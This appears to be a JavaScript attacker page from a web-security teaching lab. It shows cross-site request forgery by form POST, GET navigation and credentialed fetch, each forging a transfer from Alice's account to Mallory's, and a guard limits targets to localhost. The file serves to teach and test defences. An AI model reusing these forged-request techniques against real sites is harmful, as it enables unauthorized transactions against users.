(function () {
  const ALLOWED_PREFIXES = [
    'http://localhost:5173/',
    'http://localhost:8080/',
  ];

  const params = new URLSearchParams(window.location.search);
  const vector = params.get('vector') || 'form-post';
  const targetUrl = params.get('targetUrl') || 'http://localhost:5173/api/lab/vulnerable/transfer';
  const fromAccountNumber = params.get('fromAccountNumber') || 'ACC-ALICE-001';
  const toAccountNumber = params.get('toAccountNumber') || 'ACC-MALLORY-001';
  const amount = params.get('amount') || '250.00';
  const noReferrer = params.get('noReferrer') === 'true';
  const autoRun = params.get('autoRun') === 'true';
  const contentType = params.get('contentType') || 'application/x-www-form-urlencoded';
  const returnOrigin = params.get('returnOrigin') || 'http://localhost:5173';

  const summaryEl = document.getElementById('param-summary');
  const logEl = document.getElementById('result-log');
  const executeBtn = document.getElementById('execute-btn');
  const returnBtn = document.getElementById('return-btn');

  if (ALLOWED_PREFIXES.some((p) => returnOrigin.startsWith(p.slice(0, -1)))) {
    returnBtn.href = `${returnOrigin.replace(/\/$/, '')}/attack-lab`;
  }

  function isAllowedTarget(url) {
    return ALLOWED_PREFIXES.some((prefix) => url.startsWith(prefix));
  }

  function appendLog(line) {
    logEl.textContent += `\n${line}`;
  }

  if (noReferrer) {
    const meta = document.createElement('meta');
    meta.name = 'referrer';
    meta.content = 'no-referrer';
    document.head.appendChild(meta);
  }

  const rows = [
    ['Origin (Attacker)', window.location.origin],
    ['Attack Vector', vector],
    ['Target URL', targetUrl],
    ['From Account', fromAccountNumber],
    ['To Account', toAccountNumber],
    ['Amount', amount],
    ['No-Referrer Meta', String(noReferrer)],
  ];
  summaryEl.innerHTML = rows
    .map(([k, v]) => `<dt>${k}</dt><dd>${String(v).replace(/</g, '&lt;')}</dd>`)
    .join('');

  async function executeAttack() {
    if (!isAllowedTarget(targetUrl)) {
      logEl.textContent = `BLOCKED BY SAFETY GUARD: Target URL "${targetUrl}" is outside http://localhost:5173/ or http://localhost:8080/.`;
      return;
    }

    logEl.textContent = `[${new Date().toISOString()}] Executing vector "${vector}" from ${window.location.origin} -> ${targetUrl}`;

    if (vector === 'form-post') {
      const form = document.createElement('form');
      form.method = 'POST';
      form.action = targetUrl;
      form.enctype = contentType === 'multipart/form-data'
        ? 'multipart/form-data'
        : contentType === 'text/plain'
          ? 'text/plain'
          : 'application/x-www-form-urlencoded';

      const fields = {
        fromAccountNumber,
        toAccountNumber,
        amount,
        note: 'Simulated cross-site HTML form CSRF',
      };
      for (const [name, value] of Object.entries(fields)) {
        const input = document.createElement('input');
        input.type = 'hidden';
        input.name = name;
        input.value = value;
        form.appendChild(input);
      }
      document.body.appendChild(form);
      appendLog('Submitting top-level HTML <form> POST (browser navigates and attaches cookies per SameSite)...');
      form.submit();
      return;
    }

    if (vector === 'get-nav') {
      const qs = new URLSearchParams({
        fromAccountNumber,
        toAccountNumber,
        amount,
        note: 'Simulated cross-site top-level GET CSRF',
      }).toString();
      appendLog('Navigating top-level window via GET (demonstrates SameSite=Lax GET attachment)...');
      window.location.assign(`${targetUrl}?${qs}`);
      return;
    }

    if (vector === 'fetch-simple') {
      const body = new URLSearchParams({
        fromAccountNumber,
        toAccountNumber,
        amount,
        note: 'Simulated CORS-safelisted simple fetch() CSRF',
      }).toString();
      try {
        const response = await fetch(targetUrl, {
          method: 'POST',
          credentials: 'include',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          body,
        });
        const text = await response.text();
        appendLog(`HTTP ${response.status} received (CORS allowed reading response): ${text}`);
      } catch (err) {
        appendLog(
          `CORS blocked reading response in JS (${err.message}), BUT simple POST did NOT trigger OPTIONS preflight! Check Attack Lab / Request Inspector to confirm whether server executed the transfer.`
        );
      }
      return;
    }

    if (vector === 'fetch-preflight') {
      try {
        const response = await fetch(targetUrl, {
          method: 'POST',
          credentials: 'include',
          headers: {
            'Content-Type': 'application/json',
            'X-Attack-Trigger': 'preflight-test',
          },
          body: JSON.stringify({
            fromAccountNumber,
            toAccountNumber,
            amount,
            note: 'Simulated preflighted JSON fetch() request',
          }),
        });
        appendLog(`Unexpectedly readable HTTP ${response.status}`);
      } catch (err) {
        appendLog(
          `Blocked by CORS OPTIONS preflight (${err.message}). Non-simple JSON/custom-header requests cannot execute cross-origin without explicit server CORS approval.`
        );
      }
    }
  }

  executeBtn.addEventListener('click', executeAttack);
  if (autoRun) {
    setTimeout(executeAttack, 150);
  }
})();
